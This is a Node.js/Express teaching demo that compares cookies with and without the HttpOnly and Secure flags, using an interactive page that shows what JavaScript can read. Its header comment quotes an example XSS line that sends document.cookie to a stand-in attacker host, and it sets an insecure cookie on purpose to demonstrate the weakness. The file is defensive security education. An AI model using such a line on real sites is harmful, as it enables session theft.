// =============================================================================
// 🟡 LEVEL 2: Cookie Security Flags: HttpOnly & Secure Attributes
// =============================================================================
//
// 🧠 THE TWO DEADLIEST COOKIE VULNERABILITIES:
// -----------------------------------------------------------------------------
// 1. XSS (Cross-Site Scripting):
//    An attacker injects malicious JavaScript onto your page (e.g., via an unescaped
//    comment or search bar). That script executes:
//    `fetch('https://evil-hacker.com/steal?c=' + document.cookie)`
//    If your session or auth token is in a regular cookie, the attacker steals it!
//
// 2. MITM (Man-in-the-Middle Packet Sniffing):
//    A user connects to public airport or coffee shop Wi-Fi without encryption.
//    If cookies are sent over unencrypted HTTP, any eavesdropper with Wireshark
//    reads the cookie in plaintext and hijacks the account!
//
// 🛡️ THE DEFENSES:
// -----------------------------------------------------------------------------
// 1. `httpOnly: true` (The XSS Shield):
//    Tells the browser: "Only include this cookie in HTTP request headers.
//    DO NOT expose this cookie to client-side JavaScript (`document.cookie` is BLOCKED)."
//    Even if an attacker gets full XSS script execution on your page,
//    they CANNOT read or steal an HttpOnly cookie!
//
// 2. `secure: true` (The MITM / HTTPS Shield):
//    Tells the browser: "NEVER send this cookie over unencrypted HTTP.
//    ONLY transmit this cookie when the connection is encrypted with HTTPS/TLS."
//    (Note: On localhost in dev, secure: false is typically used, or HTTPS proxy).
// =============================================================================

const express = require('express');
const cookieParser = require('cookie-parser');

const app = express();
const PORT = process.env.PORT || 7002;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(cookieParser());

// -----------------------------------------------------------------------------
// 1. API Endpoints
// -----------------------------------------------------------------------------

// Inspect server cookie jar
app.get('/api/cookies/server-jar', (req, res) => {
  res.json({
    totalReceived: Object.keys(req.cookies).length,
    cookies: req.cookies
  });
});

// Set Vulnerable / Client-Accessible Cookie (httpOnly: false)
app.post('/api/cookies/set-vulnerable', (req, res) => {
  const { token = 'secret_session_token_xyz_999' } = req.body;

  res.cookie('vulnerable_auth_token', token, {
    httpOnly: false, // ⚠️ DANGEROUS for sensitive data! Accessible by document.cookie!
    maxAge: 1000 * 60 * 60, // 1 hour
    sameSite: 'lax'
  });

  res.json({
    success: true,
    name: 'vulnerable_auth_token',
    value: token,
    flags: { httpOnly: false, secure: false, sameSite: 'lax' },
    warning: '⚠️ DANGER: document.cookie can read this token! Susceptible to XSS theft.'
  });
});

// Set Protected / Hardened Cookie (httpOnly: true, secure flag options)
app.post('/api/cookies/set-protected', (req, res) => {
  const { token = 'super_vault_token_abc_777', simulateSecure = false } = req.body;

  res.cookie('vault_auth_token', token, {
    httpOnly: true, // 🛡️ SHIELD: Invisible to client-side JavaScript!
    secure: simulateSecure, // In production, always true for HTTPS
    maxAge: 1000 * 60 * 60,
    sameSite: 'lax'
  });

  res.json({
    success: true,
    name: 'vault_auth_token',
    value: token,
    flags: { httpOnly: true, secure: simulateSecure, sameSite: 'lax' },
    benefit: '🛡️ SECURE: document.cookie returns EMPTY STRING for this cookie! Immune to XSS theft.'
  });
});

// Clear both test cookies
app.post('/api/cookies/clear-all', (req, res) => {
  res.clearCookie('vulnerable_auth_token');
  res.clearCookie('vault_auth_token');
  res.json({ success: true, message: 'All test cookies cleared from browser jar!' });
});

// -----------------------------------------------------------------------------
// 2. Interactive Visual Frontend
// -----------------------------------------------------------------------------
app.get('/', (req, res) => {
  res.send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Level 2: Cookie Security (HttpOnly & Secure)</title>
  <link href="https://fonts.googleapis.com/css2?family=Plus+Jakarta+Sans:wght@400;500;600;700;800&family=JetBrains+Mono:wght@400;500;600&display=swap" rel="stylesheet">
  <style>
    :root {
      --bg: #090d16;
      --card-bg: #111827;
      --card-border: #1f2937;
      --accent: #38bdf8;
      --accent-green: #34d399;
      --accent-red: #f87171;
      --accent-yellow: #fbbf24;
      --text: #f3f4f6;
      --text-muted: #9ca3af;
      --code-bg: #030712;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      background: var(--bg);
      color: var(--text);
      font-family: 'Plus Jakarta Sans', sans-serif;
      min-height: 100vh;
      padding: 2.5rem 1.5rem;
    }
    .container { max-width: 1050px; margin: 0 auto; }
    header { margin-bottom: 2rem; border-bottom: 1px solid var(--card-border); padding-bottom: 1.5rem; }
    .badge {
      display: inline-block;
      padding: 0.35rem 0.85rem;
      border-radius: 9999px;
      font-size: 0.75rem;
      font-weight: 700;
      text-transform: uppercase;
      letter-spacing: 0.05em;
      background: rgba(56, 189, 248, 0.15);
      color: var(--accent);
      border: 1px solid rgba(56, 189, 248, 0.3);
      margin-bottom: 0.75rem;
    }
    h1 { font-size: 2.1rem; font-weight: 800; letter-spacing: -0.02em; margin-bottom: 0.5rem; }
    .subtitle { color: var(--text-muted); font-size: 1.05rem; }

    .grid-2 { display: grid; grid-template-columns: 1fr 1fr; gap: 1.5rem; margin-bottom: 2rem; }
    @media (max-width: 768px) { .grid-2 { grid-template-columns: 1fr; } }

    .card {
      background: var(--card-bg);
      border: 1px solid var(--card-border);
      border-radius: 14px;
      padding: 1.5rem;
      position: relative;
    }
    .card h2 { font-size: 1.2rem; margin-bottom: 1rem; display: flex; align-items: center; gap: 0.5rem; }
    
    .form-group { margin-bottom: 1rem; }
    label { display: block; font-size: 0.85rem; color: var(--text-muted); margin-bottom: 0.4rem; }
    input[type="text"] {
      width: 100%;
      background: var(--code-bg);
      border: 1px solid var(--card-border);
      color: var(--text);
      padding: 0.75rem 1rem;
      border-radius: 8px;
      font-family: 'JetBrains Mono', monospace;
      font-size: 0.9rem;
    }
    .btn {
      width: 100%;
      padding: 0.75rem 1rem;
      border-radius: 8px;
      font-size: 0.9rem;
      font-weight: 600;
      cursor: pointer;
      border: none;
      transition: all 0.2s;
    }
    .btn-red { background: #dc2626; color: white; }
    .btn-red:hover { background: #b91c1c; }
    .btn-green { background: #059669; color: white; }
    .btn-green:hover { background: #047857; }
    .btn-outline { background: transparent; border: 1px solid var(--card-border); color: var(--text-muted); }
    .btn-outline:hover { background: #1f2937; color: var(--text); }

    .cookie-inspector-grid {
      display: grid;
      grid-template-columns: 1fr 1fr;
      gap: 1.5rem;
      margin-bottom: 2rem;
    }
    @media (max-width: 768px) { .cookie-inspector-grid { grid-template-columns: 1fr; } }

    .inspector-box {
      background: var(--code-bg);
      border-radius: 10px;
      padding: 1.25rem;
      border: 1px solid var(--card-border);
    }
    .inspector-title { font-size: 0.9rem; font-weight: 700; margin-bottom: 0.5rem; display: flex; justify-content: space-between; }
    .log-content {
      font-family: 'JetBrains Mono', monospace;
      font-size: 0.85rem;
      color: #94a3b8;
      white-space: pre-wrap;
      word-break: break-all;
      min-height: 120px;
      line-height: 1.5;
    }

    .callout {
      background: rgba(251, 191, 36, 0.08);
      border-left: 4px solid var(--accent-yellow);
      border-radius: 0 10px 10px 0;
      padding: 1.25rem;
      margin-bottom: 2rem;
    }
    .callout-title { font-weight: 700; color: var(--accent-yellow); font-size: 0.95rem; margin-bottom: 0.4rem; }
    .callout p { font-size: 0.9rem; line-height: 1.5; color: #d1d5db; }

    .interview-box {
      background: #1e1b4b;
      border: 1px solid #4338ca;
      border-radius: 12px;
      padding: 1.5rem;
      margin-top: 2rem;
    }
    .interview-badge {
      display: inline-block;
      background: #4f46e5;
      color: white;
      font-size: 0.75rem;
      font-weight: 700;
      padding: 0.25rem 0.6rem;
      border-radius: 6px;
      margin-bottom: 0.75rem;
    }
    .interview-q { font-size: 1.1rem; font-weight: 700; color: #e0e7ff; margin-bottom: 0.75rem; }
    .interview-a { font-size: 0.9rem; color: #c7d2fe; line-height: 1.6; }
    .interview-a ul { margin-left: 1.25rem; margin-top: 0.5rem; }
    .interview-a li { margin-bottom: 0.35rem; }
  </style>
</head>
<body>
  <div class="container">
    <header>
      <span class="badge">Level 2 of 5 • Security Attributes</span>
      <h1>Cookie Security: HttpOnly & Secure Flags</h1>
      <p class="subtitle">Witness live why setting <code>httpOnly: true</code> stops Cross-Site Scripting (XSS) token theft in its tracks.</p>
    </header>

    <div class="callout">
      <div class="callout-title">💡 The Core Concept: JS Access vs Server Transport</div>
      <p>
        When you set a cookie with <code>httpOnly: true</code>, the browser STILL automatically sends the cookie to the server on every request!
        The ONLY difference is that client JavaScript (<code>document.cookie</code>) cannot read, inspect, or steal it.
      </p>
    </div>

    <div class="grid-2">
      <!-- Insecure Card -->
      <div class="card" style="border-color: rgba(248, 113, 113, 0.4);">
        <h2>⚠️ Insecure Cookie (httpOnly: false)</h2>
        <p style="font-size: 0.85rem; color: var(--text-muted); margin-bottom: 1rem;">
          Simulates an authentication token stored without httpOnly protection.
        </p>
        <div class="form-group">
          <label>Token Payload:</label>
          <input type="text" id="vulnerableInput" value="stolen_session_secret_999">
        </div>
        <button class="btn btn-red" onclick="setVulnerableCookie()">Set Insecure Cookie</button>
      </div>

      <!-- Secure Card -->
      <div class="card" style="border-color: rgba(52, 211, 153, 0.4);">
        <h2>🛡️ Protected Cookie (httpOnly: true)</h2>
        <p style="font-size: 0.85rem; color: var(--text-muted); margin-bottom: 1rem;">
          Simulates an authentication token protected by the HttpOnly security flag.
        </p>
        <div class="form-group">
          <label>Token Payload:</label>
          <input type="text" id="protectedInput" value="vault_protected_token_777">
        </div>
        <button class="btn btn-green" onclick="setProtectedCookie()">Set Protected (HttpOnly) Cookie</button>
      </div>
    </div>

    <!-- Live Comparison Inspector -->
    <div class="card" style="margin-bottom: 2rem;">
      <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 1rem;">
        <h2>🔍 Live Comparison: Client JS vs Server Cookie Jar</h2>
        <button class="btn btn-outline" style="width: auto; padding: 0.4rem 0.8rem;" onclick="clearAllCookies()">Clear Cookies</button>
      </div>

      <div class="cookie-inspector-grid">
        <div class="inspector-box">
          <div class="inspector-title" style="color: var(--accent-red);">
            <span>1. What JavaScript Reads (document.cookie)</span>
            <span style="font-size: 0.75rem;">XSS Attacker View</span>
          </div>
          <div class="log-content" id="clientLog">Click a button to inspect...</div>
        </div>

        <div class="inspector-box">
          <div class="inspector-title" style="color: var(--accent-green);">
            <span>2. What Server Receives (req.cookies)</span>
            <span style="font-size: 0.75rem;">Express Backend View</span>
          </div>
          <div class="log-content" id="serverLog">Click a button to inspect...</div>
        </div>
      </div>
    </div>

    <!-- Interview Question -->
    <div class="interview-box">
      <span class="interview-badge">FAANG & Senior Backend Interview Question</span>
      <div class="interview-q">"Why should authentication JWTs or session IDs be stored in an HttpOnly cookie instead of localStorage?"</div>
      <div class="interview-a">
        <strong>The Model Answer:</strong>
        <ul>
          <li><strong>The localStorage Vulnerability:</strong> Any JavaScript running on the page has full access to <code>localStorage.getItem('token')</code>. If your site has a single Cross-Site Scripting (XSS) vulnerability (from an unescaped npm package, markdown renderer, or user input), an attacker can exfiltrate all tokens in 1 line of script.</li>
          <li><strong>The HttpOnly Defense:</strong> When tokens are stored in an <code>httpOnly: true</code> cookie, the browser prevents client-side JS from accessing it entirely. Even if an attacker executes arbitrary JS on your page, they <strong>cannot steal the token</strong>.</li>
          <li><strong>Automatic Transmission:</strong> The browser automatically attaches HttpOnly cookies to matching API requests, making it both safer and seamless for stateful and stateless authentication.</li>
        </ul>
      </div>
    </div>
  </div>

  <script>
    async function refreshInspectors() {
      // 1. Client View
      const clientCookies = document.cookie;
      const clientLog = document.getElementById('clientLog');
      if (!clientCookies) {
        clientLog.innerHTML = '<span style="color: #64748b;">(Empty string - No client-readable cookies found!)</span>';
      } else {
        clientLog.innerHTML = '<span style="color: #f87171;">⚠️ EXPOSED TO JAVASCRIPT:</span>\\n' + clientCookies.split('; ').join('\\n');
      }

      // 2. Server View
      const res = await fetch('/api/cookies/server-jar');
      const data = await res.json();
      const serverLog = document.getElementById('serverLog');
      serverLog.textContent = JSON.stringify(data.cookies, null, 2);
    }

    async function setVulnerableCookie() {
      const token = document.getElementById('vulnerableInput').value;
      await fetch('/api/cookies/set-vulnerable', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ token })
      });
      await refreshInspectors();
    }

    async function setProtectedCookie() {
      const token = document.getElementById('protectedInput').value;
      await fetch('/api/cookies/set-protected', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ token, simulateSecure: false })
      });
      await refreshInspectors();
    }

    async function clearAllCookies() {
      await fetch('/api/cookies/clear-all', { method: 'POST' });
      await refreshInspectors();
    }

    // Initial load
    refreshInspectors();
  </script>
</body>
</html>`);
});

app.listen(PORT, () => {
  console.log(`\n======================================================`);
  console.log(`🍪 LEVEL 2: Cookie Security (HttpOnly & Secure)`);
  console.log(`🚀 Server running on: http://localhost:${PORT}`);
  console.log(`======================================================\n`);
});
